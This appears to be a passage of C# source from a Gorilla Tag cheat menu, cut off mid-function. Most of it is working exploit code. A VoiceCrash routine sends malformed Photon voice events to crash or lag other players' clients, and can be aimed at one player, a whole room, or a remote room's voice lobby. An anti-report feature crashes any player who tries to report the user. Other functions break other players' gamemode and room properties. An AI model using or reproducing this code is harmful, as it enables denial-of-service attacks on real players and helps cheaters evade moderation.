            foreach (Player player in PhotonNetwork.PlayerList)
            {
                Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, false } };
                player.SetCustomProperties(props);
            }
        }

        public static void GamemodeExcludeAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, false } };
                    nearbyPlayer.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void GamemodeExcludeOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, false } };
                    rig.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void BreakGamemode(bool breaking)
        {
            Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, !breaking } };

            foreach (Player player in PhotonNetwork.PlayerList)
                player.SetCustomProperties(props);
        }

        public static void BreakNetworkTriggers()
        {
            string queue = Manager.GetIndex("Switch to Modded Gamemode").enabled ? References.Computer.currentQueue + "MODDED_" : References.Computer.currentQueue;
            Hashtable hash = new Hashtable
            {
                {RoomConfig.Room_GameModePropKey, string.Join("", References.Computer.allowedMapsToJoin) + queue + References.Computer.currentGameMode.Value }
            };
            PhotonNetwork.CurrentRoom.SetCustomProperties(hash);
        }

        public static void KickNetworkTriggers()
        {
            if (ManagerRegistry.NetworkSystem.SessionIsPrivate)
                Overpowered.SetRoomStatus(false);

            Hashtable hash = new Hashtable
            {
                { RoomConfig.Room_GameModePropKey, string.Empty }
            };
            PhotonNetwork.CurrentRoom.SetCustomProperties(hash);
        }
        public static void SpazGamemode()
        {
            if (Time.time > spazGamemodeDelay)
            {
                ChangeGamemode((GameModeType)Random.Range(0, (int)GameModeType.Count));
                spazGamemodeDelay = Time.time + 0.1f;
            }
        }
        public static void ChangeGamemode(GameModeType gamemode)
        {
            if (!Networking.InRoom)
                return;

            ManagerRegistry.NetworkSystem.NetDestroy(GameMode.activeNetworkHandler.NetView.gameObject);

            Hashtable hash = new Hashtable
            {
                {
                    RoomConfig.Room_GameModePropKey,
                    new GameModeString
                    {
                        zone = ManagerRegistry.PhotonNetworkController.currentJoinTrigger.networkZone,
                        queue = moddedGamemode ? References.Computer.currentQueue + "MODDED_" : References.Computer.currentQueue,
                        gameType = gamemode.ToString()
                    }.ToString()
                }
            };
            PhotonNetwork.CurrentRoom.SetCustomProperties(hash);
        }

        public static void BanSelf()
        {
            for (int i = 0; i > 2; i++)
            {
                ManagerRegistry.GorillaServer.CheckForBadName(new CheckForBadNameRequest
                {
                    name = References.Computer.anywhereTwoWeek[Random.Range(0, References.Computer.anywhereTwoWeek.Length)],
                    forRoom = true,
                    forTroop = false
                }, null, null);
            }
        }
        #endregion

        #region Steam Crash / Voice Lag


        public enum WiretapCrashMode { Highest, Lowest, All }

        private static float _crashGunNext;
        private static float _crashAllNext;
        private static float _lagAllNext;
        private static float _lagGunNext;
        private static float _leaderboardCrashDelay;
        private static float _leaderboardCrashUntil;
        private static Player _leaderboardCrashTarget;
        private static float _antiReportCrashDelay;
        private static bool _wiretapCrashRunning;

        private const int CrashBurst = 20;
        private const int LagBurst = 1;
        private const float CrashGunInterval = 0.1f;
        private const float CrashAllInterval = 0.5f;
        private const float LagAllInterval = 2f;
        private const float LagGunInterval = 2f;
        private const float TouchRadius = 0.2f;
        private const float TouchRadiusSqr = TouchRadius * TouchRadius;
        private static readonly Dictionary<int, float> _touchCooldown = new Dictionary<int, float>();
        private static readonly Dictionary<int, float> _lagTouchCooldown = new Dictionary<int, float>();
        private const float CosmeticHitRadius = 0.25f;
        private const float CosmeticHitRadiusSqr = CosmeticHitRadius * CosmeticHitRadius;
        private static readonly Dictionary<int, float> _cosmeticTouchCooldown = new Dictionary<int, float>();

        public static void EnableAntiMute() => AntiMute.enabled = true;
        public static void DisableAntiMute() => AntiMute.enabled = false;

        public static void WarnAntiMute()
        {
            if (!AntiMute.enabled)
                Notifications.SendFormat("yellow", "TIP", "This mod works better with Anti Mute turned on.");
        }

        public static void SteamCrashGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _crashGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _crashGunNext = Time.unscaledTime + CrashGunInterval;
                        VoiceCrash.FireBurst(actor, CrashBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void SteamCrashAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _crashAllNext)
                return;

            _crashAllNext = Time.unscaledTime + CrashAllInterval;
            VoiceCrash.FireBurst(0, CrashBurst);
        }

        public static void AntiReportCrash()
        {
            if (Time.time <= _antiReportCrashDelay)
                return;

            Safety.AntiReport((vrrig, position) =>
            {
                _antiReportCrashDelay = Time.time + 0.1f;
                int actor = vrrig.GetPlayer().ActorNumber;
                if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    VoiceCrash.FireBurst(actor, CrashBurst);
                Notifications.SendFormat("purple", "ANTI-REPORT", GetPlayerFromVRRig(vrrig).NickName + " attempted to report you, they have been crashed.");
            });
        }

        public static void LeaderboardCrash()
        {
            if (!PhotonNetwork.InRoom)
            {
                _leaderboardCrashTarget = null;
                return;
            }

            if (Time.time > _leaderboardCrashUntil)
                _leaderboardCrashTarget = null;

            if (Time.time > _leaderboardCrashDelay && _leaderboardCrashTarget != null)
            {
                _leaderboardCrashDelay = Time.time + 0.1f;
                int actor = _leaderboardCrashTarget.ActorNumber;
                if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    VoiceCrash.FireBurst(actor, CrashBurst);
            }

            try
            {
                foreach (GorillaScoreBoard scoreboard in GorillaScoreboardTotalUpdater.allScoreboards)
                {
                    if (scoreboard.buttonText.text.Contains("REPORT"))
                        scoreboard.buttonText.text = scoreboard.buttonText.text.Replace("REPORT", "CRASH");
                }

                foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
                {
                    if (line.linePlayer != null && line.linePlayer.ActorNumber == PhotonNetwork.LocalPlayer.ActorNumber)
                        continue;

                    if (line.reportInProgress)
                    {
                        _leaderboardCrashUntil = Time.time + 1f;
                        _leaderboardCrashTarget = NetPlayerToPlayer(line.linePlayer);
                        line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                    }
                }
            }
            catch { }
        }

        public static void SteamCrashOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_touchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _touchCooldown[actor] = now + 0.1f;
                VoiceCrash.FireBurst(actor, CrashBurst);
            }
        }

        public static void CrashOnCosmeticTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            var held = new List<Transform>();
            try
            {
                var transObs = TransferrableObjectManager.transObs;
                if (transObs != null)
                {
                    foreach (TransferrableObject t in transObs)
                    {
                        if (t == null || t.ownerRig == null || !t.ownerRig.IsLocal())
                            continue;
                        if (t.InHand() || t.InLeftHand() || t.InRightHand())
                            held.Add(t.transform);
                    }
                }
            }
            catch { }

            if (held.Count == 0)
                return;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_cosmeticTouchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;

                Transform head = rig.head != null ? rig.head.rigTarget : null;
                if (head == null)
                    continue;

                Vector3 hp = head.position;
                if (!CosmeticTouches(held, hp))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _cosmeticTouchCooldown[actor] = now + 0.1f;
                VoiceCrash.FireBurst(actor, CrashBurst);
            }
        }

        private static bool CosmeticTouches(List<Transform> held, Vector3 point)
        {
            foreach (Transform h in held)
            {
                if (h == null)
                    continue;

                Collider[] cols = h.GetComponentsInChildren<Collider>();
                foreach (Collider col in cols)
                {
                    if (col == null || !col.enabled)
                        continue;
                    if ((col.ClosestPoint(point) - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                        return true;
                }

                if ((h.position - point).sqrMagnitude <= CosmeticHitRadiusSqr)
                    return true;
            }
            return false;
        }

        public static void SteamVoiceLagAll()
        {
            if (!PhotonNetwork.InRoom)
                return;
            if (Time.unscaledTime < _lagAllNext)
                return;

            _lagAllNext = Time.unscaledTime + LagAllInterval;
            VoiceCrash.FireLagPulse(0, LagBurst);
        }

        public static void SteamVoiceLagGun()
        {
            GunLibrary.Aim(gunData =>
            {
                RaycastHit ray = gunData.Ray;

                if (GunLibrary.gunLocked && GunLibrary.lockTarget != null && Time.unscaledTime >= _lagGunNext)
                {
                    int actor = GunLibrary.lockTarget.GetPlayer().ActorNumber;
                    if (VoiceCrash.MainToVoiceActor(actor) > 0)
                    {
                        _lagGunNext = Time.unscaledTime + LagGunInterval;
                        VoiceCrash.FireLagPulse(actor, LagBurst);
                    }
                }

                if (GunLibrary.GetGunInput(true))
                {
                    VRRig gunTarget = ray.collider.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        GunLibrary.gunLocked = true;
                        GunLibrary.lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (GunLibrary.gunLocked)
                    {
                        GunLibrary.gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void SteamVoiceLagOnTouch()
        {
            if (!PhotonNetwork.InRoom)
                return;

            VRRig local = References.LocalRig;
            if (local == null)
                return;

            Transform lh = local.leftHandTransform;
            Transform rh = local.rightHandTransform;
            if (lh == null && rh == null)
                return;

            Vector3 lhp = lh != null ? lh.position : Vector3.zero;
            Vector3 rhp = rh != null ? rh.position : Vector3.zero;
            bool hasL = lh != null, hasR = rh != null;

            float now = Time.unscaledTime;

            foreach (VRRig rig in ActiveRigs)
            {
                if (rig == null || rig == local || rig.Creator == null)
                    continue;

                int actor = rig.Creator.ActorNumber;
                if (_lagTouchCooldown.TryGetValue(actor, out float next) && now < next)
                    continue;
                if (!Touching(rig, hasL, lhp, hasR, rhp))
                    continue;
                if (VoiceCrash.MainToVoiceActor(actor) <= 0)
                    continue;

                _lagTouchCooldown[actor] = now + 2f;
                VoiceCrash.FireLagPulse(actor, LagBurst);
            }
        }

        private static bool Touching(VRRig target, bool hasL, Vector3 lhp, bool hasR, Vector3 rhp)
        {
            Transform body = target.bodyTransform != null ? target.bodyTransform : target.transform;
            Transform head = target.head != null ? target.head.rigTarget : null;
            Transform tlh = target.leftHandTransform;
            Transform trh = target.rightHandTransform;

            if (InRange(hasL, lhp, hasR, rhp, body.position)) return true;
            if (head != null && InRange(hasL, lhp, hasR, rhp, head.position)) return true;
            if (tlh != null && InRange(hasL, lhp, hasR, rhp, tlh.position)) return true;
            if (trh != null && InRange(hasL, lhp, hasR, rhp, trh.position)) return true;
            return false;
        }

        private static bool InRange(bool hasL, Vector3 lhp, bool hasR, Vector3 rhp, Vector3 p)
        {
            return (hasL && (lhp - p).sqrMagnitude <= TouchRadiusSqr)
                || (hasR && (rhp - p).sqrMagnitude <= TouchRadiusSqr);
        }

        public static void CrashRoomPrompt() => CrashRoom.Prompt();

        public static void PromptWiretapCrash(WiretapCrashMode mode)
        {
            PromptText("What room's voice lobby should be crashed? You will not join their game.", () =>
            {
                string code = keyboardInput;
                if (string.IsNullOrWhiteSpace(code))
                {
                    Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                    return;
                }
                Coroutines.instance.StartCoroutine(WiretapCrashRoutine(code.Trim().ToUpper(), mode));
            }, null, "Done", "Cancel");
        }

        private static IEnumerator WiretapCrashRoutine(string roomCode, WiretapCrashMode mode)
        {
            if (_wiretapCrashRunning)
                yield break;
            _wiretapCrashRunning = true;

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice?.Client == null)
            {
                Notifications.SendFormat("red", "ERROR", "The voice client is not available.");
                _wiretapCrashRunning = false;
                yield break;
            }

            if (voice.Client.LoadBalancingPeer.PeerState == PeerStateValue.Disconnected)
            {
                AppSettings settings = new AppSettings();
                PhotonNetwork.PhotonServerSettings.AppSettings.CopyTo(settings);
                if (!string.IsNullOrEmpty(PhotonNetwork.CloudRegion))
                    settings.FixedRegion = PhotonNetwork.CloudRegion;

                if (PhotonNetwork.AuthValues != null)
                    voice.Client.AuthValues = PhotonNetwork.AuthValues.CopyTo(new AuthenticationValues());
                voice.Client.AuthMode = PhotonNetwork.NetworkingClient.AuthMode;
                voice.Client.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode;
                voice.Client.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol;

                voice.ConnectUsingSettings(settings);
            }

            float deadline = Time.time + 10f;
            while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Joined && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            if (voice.ClientState == ClientState.Disconnected)
            {
                Notifications.SendFormat("red", "ERROR", "Could not connect to the voice server.");
                _wiretapCrashRunning = false;
                yield break;
            }

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                deadline = Time.time + 10f;
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            deadline = Time.time + 10f;
            while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            string voiceRoomName = roomCode + PhotonVoiceNetwork.VoiceRoomNameSuffix;
            if (voice.ClientState == ClientState.Disconnected || !voice.Client.OpJoinRoom(new EnterRoomParams { RoomName = voiceRoomName }))
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                _wiretapCrashRunning = false;
                Coroutines.instance.StartCoroutine(RestoreVoice(voice));
                yield break;
            }

            deadline = Time.time + 10f;
            while (!voice.Client.InRoom && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                yield return null;

            if (!voice.Client.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                _wiretapCrashRunning = false;
                Coroutines.instance.StartCoroutine(RestoreVoice(voice));
                yield break;
            }

            Notifications.SendFormat("purple", "VOICE CRASH", $"Joined voice lobby of {roomCode}. Sending crash...");

            yield return new WaitForSeconds(0.75f);

            int me = voice.Client.LocalPlayer?.ActorNumber ?? -1;
            List<int> actors = new List<int>();
            Photon.Realtime.Room vr = voice.Client.CurrentRoom;
            if (vr != null)
                foreach (Player p in vr.Players.Values)
                    if (p != null && p.ActorNumber != me)
                        actors.Add(p.ActorNumber);

            if (actors.Count == 0)
            {
                Notifications.SendFormat("yellow", "VOICE CRASH", "No players found in that voice lobby.");
            }
            else
            {
                int[] targets;
                switch (mode)
                {
                    case WiretapCrashMode.Highest: targets = new[] { actors.Max() }; break;
                    case WiretapCrashMode.Lowest: targets = new[] { actors.Min() }; break;
                    default: targets = actors.ToArray(); break;
                }

                bool sent = false;
                for (int i = 0; i < 5; i++)
                {
                    if (VoiceCrash.FireBurstToActors(targets, CrashBurst))
                        sent = true;
                    yield return new WaitForSeconds(0.15f);
                }

                if (sent)
                    Notifications.SendFormat("green", "VOICE CRASH", $"Crashed {targets.Length} player(s) in {roomCode}.");
                else
                    Notifications.SendFormat("yellow", "VOICE CRASH", "No local voice stream available to crash with.");
            }

            _wiretapCrashRunning = false;
            yield return RestoreVoice(voice);
        }

        private static IEnumerator RestoreVoice(PhotonVoiceNetwork voice)
        {
            if (voice?.Client == null)
                yield break;

            float deadline = Time.time + 15f;
            while (Time.time < deadline && (voice.ClientState == ClientState.Joining || voice.ClientState == ClientState.JoiningLobby ||
                   voice.ClientState == ClientState.ConnectingToMasterServer || voice.ClientState == ClientState.ConnectingToGameServer))
                yield return null;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            if (PhotonNetwork.InRoom)
            {
                while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                    yield return null;

                if (voice.ClientState == ClientState.ConnectedToMasterServer)
                    voice.Client.OpJoinOrCreateRoom(new EnterRoomParams
                    {
                        RoomName = PhotonNetwork.CurrentRoom.Name + PhotonVoiceNetwork.VoiceRoomNameSuffix,
                        RoomOptions = new RoomOptions { IsVisible = false, PublishUserId = true }
                    });
            }
            else if (voice.Client.IsConnected)
                voice.Disconnect();
        }

        #endregion

    public static class VoiceCrash
    {
        public static int FrameDurationUs = int.MaxValue;

        private static readonly Dictionary<int, int> _actorMap = new Dictionary<int, int>();
        private static float _actorMapStamp;
        private const float ActorMapTtl = 1.5f;

        private static readonly Dictionary<int, int> _viewCache = new Dictionary<int, int>();
        private static float _viewCacheStamp;
        private const float ViewCacheTtl = 2f;

        private static Codec[] _codecValues;

        public static int MainToVoiceActor(int mainActor)
        {
            if (mainActor <= 0) return -1;

            if (Time.realtimeSinceStartup - _actorMapStamp > ActorMapTtl)
            {
                RebuildActorMap();
                _actorMapStamp = Time.realtimeSinceStartup;
            }

            return _actorMap.TryGetValue(mainActor, out int v) ? v : -1;
        }

        private static string NormNick(string s)
        {
            if (string.IsNullOrEmpty(s)) return "";
            var sb = new StringBuilder(s.Length);
            bool inTag = false;
            foreach (char c in s)
            {
                if (c == '<') inTag = true;
                else if (c == '>') inTag = false;
                else if (!inTag && char.IsLetterOrDigit(c)) sb.Append(char.ToLowerInvariant(c));
            }
            return sb.ToString();
        }

        private static void RebuildActorMap()
        {
            _actorMap.Clear();
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance == null) return;

            LoadBalancingTransport client = instance.Client;
            Photon.Realtime.Room voiceRoom = client?.CurrentRoom;
            Photon.Realtime.Room mainRoom = PhotonNetwork.CurrentRoom;
            if (voiceRoom == null || mainRoom == null) return;

            try
            {
                if (mainRoom.LoadBalancingClient.LocalPlayer != null && voiceRoom.LoadBalancingClient.LocalPlayer != null)
                    _actorMap[mainRoom.LoadBalancingClient.LocalPlayer.ActorNumber] = voiceRoom.LoadBalancingClient.LocalPlayer.ActorNumber;
            }
            catch { }

            var voiceNickToActor = new Dictionary<string, int>();
            var dupeNicks = new HashSet<string>();
            foreach (Player p in voiceRoom.Players.Values)
            {
                if (p == null) continue;
                string nick = NormNick(p.NickName);
                if (nick.Length == 0) continue;
                if (voiceNickToActor.ContainsKey(nick)) dupeNicks.Add(nick);
                else voiceNickToActor[nick] = p.ActorNumber;
            }
            foreach (Player p in mainRoom.Players.Values)
            {
                if (p == null || _actorMap.ContainsKey(p.ActorNumber)) continue;
                string nick = NormNick(p.NickName);
                if (nick.Length == 0 || dupeNicks.Contains(nick)) continue;
                if (voiceNickToActor.TryGetValue(nick, out int va))
                    _actorMap[p.ActorNumber] = va;
            }

            foreach (Player p in mainRoom.Players.Values)
            {
                if (p == null || _actorMap.ContainsKey(p.ActorNumber) || string.IsNullOrEmpty(p.UserId)) continue;
                foreach (Player vp in voiceRoom.Players.Values)
                {
                    if (vp != null && p.UserId == vp.UserId)
                    {
                        _actorMap[p.ActorNumber] = vp.ActorNumber;
                        break;
                    }
                }
            }

            try
            {
                foreach (RemoteVoiceInfo rvi in instance.VoiceClient.RemoteVoiceInfos)
                {
                    if (rvi == null) continue;
                    if (!(rvi.Info.UserData is int viewId) || viewId <= 0) continue;
                    PhotonView pv = PhotonView.Find(viewId);
                    if (pv == null || pv.Owner == null) continue;
                    int actor = pv.Owner.ActorNumber;
                    if (actor > 0 && !_actorMap.ContainsKey(actor))
                        _actorMap[actor] = rvi.PlayerId;
                }
            }
            catch { }

            var unmapped = new List<int>();
            foreach (Player p in mainRoom.Players.Values)
                if (p != null && !_actorMap.ContainsKey(p.ActorNumber)) unmapped.Add(p.ActorNumber);

            var mappedVoice = new HashSet<int>(_actorMap.Values);
            var unmappedVoice = new List<int>();
            foreach (Player p in voiceRoom.Players.Values)
                if (p != null && !mappedVoice.Contains(p.ActorNumber)) unmappedVoice.Add(p.ActorNumber);

            if (unmapped.Count == 1 && unmappedVoice.Count == 1)
                _actorMap[unmapped[0]] = unmappedVoice[0];
        }

        public static int FindViewForMainActor(int mainActor)
        {
            if (mainActor <= 0) return -1;

            if (Time.realtimeSinceStartup - _viewCacheStamp > ViewCacheTtl)
            {
                _viewCache.Clear();
                _viewCacheStamp = Time.realtimeSinceStartup;
            }

            if (_viewCache.TryGetValue(mainActor, out int cached)) return cached;

            int best = -1;
            try
            {
                foreach (PhotonView pv in PhotonNetwork.PhotonViewCollection)
                {
                    if (pv == null || pv.ViewID <= 0 || pv.Owner == null) continue;
                    if (pv.Owner.ActorNumber != mainActor) continue;
                    if (pv.GetComponent<PhotonVoiceView>() != null) { best = pv.ViewID; break; }
                    if (best <= 0) best = pv.ViewID;
                }
            }
            catch { }

            _viewCache[mainActor] = best;
            return best;
        }

        private static List<LocalVoice> LocalVoices(PhotonVoiceNetwork pvn)
        {
            try { return pvn.VoiceClient.LocalVoices.Where(v => v != null).ToList(); }
            catch { return new List<LocalVoice>(); }
        }

        private static byte ChannelFor(Codec codec)
        {
            if (_codecValues == null) _codecValues = (Codec[])Enum.GetValues(typeof(Codec));
            int idx = Array.IndexOf(_codecValues, codec);
            return (byte)(1 + (idx < 0 ? 0 : idx));
        }

        private static byte FallbackId(LocalVoice v)
        {
            byte b = (byte)(v.ID + 137);
            return b == 0 ? (byte)137 : b;
        }

        private static Dictionary<byte, object> BuildInfo(LocalVoice local, byte voiceId, int viewId)
        {
            VoiceInfo info = local.Info;
            return new Dictionary<byte, object>
            {
                { 1, voiceId },
                { 12, info.Codec },
                { 2, info.SamplingRate },
                { 3, info.Channels },
                { 4, FrameDurationUs },
                { 5, info.Bitrate },
                { 6, info.Width },
                { 7, info.Height },
                { 8, info.FPS },
                { 9, info.KeyFrameInt },
                { 10, viewId },
                { 11, local.EvNumber }
            };
        }

        private sealed class CodecBatch
        {
            public byte Channel;
            public object[] IdPayload;
            public object[] InfoPayload;
        }

        private static List<CodecBatch> BuildBatches(List<LocalVoice> voices, int viewHint)
        {
            var batches = new List<CodecBatch>();
            foreach (var group in voices.GroupBy(v => v.Info.Codec))
            {
                var list = group.ToList();

                var ids = new List<byte>();
                foreach (var v in list) { ids.Add(v.ID); ids.Add(FallbackId(v)); }

                var infos = new List<object>();
                foreach (var v in list)
                {
                    int ud = v.Info.UserData is int i ? i : -1;
                    infos.Add(BuildInfo(v, v.ID, ud));
                    if (viewHint > 0 && viewHint != ud)
                        infos.Add(BuildInfo(v, v.ID, viewHint));
                    infos.Add(BuildInfo(v, FallbackId(v), viewHint > 0 ? viewHint : ud));
                }

                batches.Add(new CodecBatch
                {
                    Channel = ChannelFor(group.Key),
                    IdPayload = new object[] { (byte)0, (byte)2, ids.Distinct().ToArray() },
                    InfoPayload = new object[] { (byte)0, (byte)1, infos.ToArray() }
                });
            }
            return batches;
        }

        private static int[] AllVoiceTargets()
        {
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client?.CurrentRoom == null) return null;

            Photon.Realtime.Room room = instance.Client.CurrentRoom;
            int me = instance.Client.LocalPlayer?.ActorNumber ?? -1;
            var targets = new List<int>((int)room.PlayerCount);
            foreach (Player p in room.Players.Values)
                if (p != null && p.ActorNumber != me) targets.Add(p.ActorNumber);

            return targets.Count > 0 ? targets.ToArray() : null;
        }

        public static void FireBurst(int targetMainActor, int count)
        {
            if (count <= 0) return;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return;

            int[] targets;
            int viewHint;
            if (targetMainActor == 0)
            {
                targets = AllVoiceTargets();
                if (targets == null) return;
                viewHint = -1;
            }
            else
            {
                int voiceActor = MainToVoiceActor(targetMainActor);
                if (voiceActor <= 0) return;
                targets = new[] { voiceActor };
                viewHint = FindViewForMainActor(targetMainActor);
            }

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return;

            List<CodecBatch> batches = BuildBatches(voices, viewHint);
            if (batches.Count == 0) return;

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = targets };

            for (int i = 0; i < count; i++)
            {
                foreach (var batch in batches)
                {
                    var send = new SendOptions { Reliability = true, Channel = batch.Channel };
                    try
                    {
                        transport.OpRaiseEvent(202, batch.IdPayload, opts, send);
                        transport.OpRaiseEvent(202, batch.InfoPayload, opts, send);
                    }
                    catch { return; }
                }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
        }

        public static bool FireBurstToActors(int[] voiceTargets, int count)
        {
            if (count <= 0 || voiceTargets == null || voiceTargets.Length == 0) return false;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return false;

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return false;

            List<CodecBatch> batches = BuildBatches(voices, -1);
            if (batches.Count == 0) return false;

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = voiceTargets };

            for (int i = 0; i < count; i++)
            {
                foreach (var batch in batches)
                {
                    var send = new SendOptions { Reliability = true, Channel = batch.Channel };
                    try
                    {
                        transport.OpRaiseEvent(202, batch.IdPayload, opts, send);
                        transport.OpRaiseEvent(202, batch.InfoPayload, opts, send);
                    }
                    catch { return false; }
                }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
            return true;
        }

        public static void FireLagPulse(int targetMainActor, int count)
        {
            if (count <= 0) return;
            PhotonVoiceNetwork instance = PhotonVoiceNetwork.Instance;
            if (instance?.Client == null || !instance.Client.InRoom) return;

            int[] targets;
            int viewHint;
            if (targetMainActor == 0)
            {
                targets = AllVoiceTargets();
                if (targets == null) return;
                viewHint = -1;
            }
            else
            {
                int voiceActor = MainToVoiceActor(targetMainActor);
                if (voiceActor <= 0) return;
                targets = new[] { voiceActor };
                viewHint = FindViewForMainActor(targetMainActor);
            }

            List<LocalVoice> voices = LocalVoices(instance);
            if (voices.Count == 0) return;

            LocalVoice v = voices[0];
            int ud = v.Info.UserData is int i ? i : -1;
            int view = viewHint > 0 ? viewHint : ud;

            VoiceInfo info = v.Info;
            var infoDict = new Dictionary<byte, object>
            {
                { 1, v.ID },
                { 12, info.Codec },
                { 2, info.SamplingRate },
                { 3, info.Channels },
                { 4, 20000 },
                { 5, info.Bitrate },
                { 6, info.Width },
                { 7, info.Height },
                { 8, info.FPS },
                { 9, info.KeyFrameInt },
                { 10, view },
                { 11, v.EvNumber }
            };

            object[] idPayload = new object[] { (byte)0, (byte)2, new byte[] { v.ID } };
            object[] infoPayload = new object[] { (byte)0, (byte)1, new object[] { infoDict } };

            LoadBalancingTransport transport = instance.Client;
            var opts = new RaiseEventOptions { TargetActors = targets };
            byte channel = ChannelFor(info.Codec);

            for (int n = 0; n < count; n++)
            {
                var send = new SendOptions { Reliability = true, Channel = channel };
                try
                {
                    transport.OpRaiseEvent(202, idPayload, opts, send);
                    transport.OpRaiseEvent(202, infoPayload, opts, send);
                }
                catch { return; }
            }

            try { transport.LoadBalancingPeer.SendOutgoingCommands(); } catch { }
        }
    }

    public static class CrashRoom
    {
        private const byte VoiceEventCode = 202;
        private const int JoinRoomOperation = 226;
        private const int SprayWindow = 200;
        private const int SprayBatch = 8;

        private static readonly int[][] Bombs =
        {
            new[] { 0, 16000, 2000000, 20000, 16000 },
            new[] { 1, 16000, 200000, 20000, 16000 },
            new[] { 2, 16000, 2, int.MaxValue, 16000 },
            new[] { 3, 16000, 2, int.MaxValue, 16000 },
            new[] { 4, 16000, 6000000, 20000, 16000 },
            new[] { 5, 16000, 2, int.MaxValue, 16000 }
        };

        private static bool _running;

        public static void Prompt()
        {
            iiMenu.Frontend.Prompts.PromptText(
                "What room should be crashed? You will not join their game.",
                () =>
                {
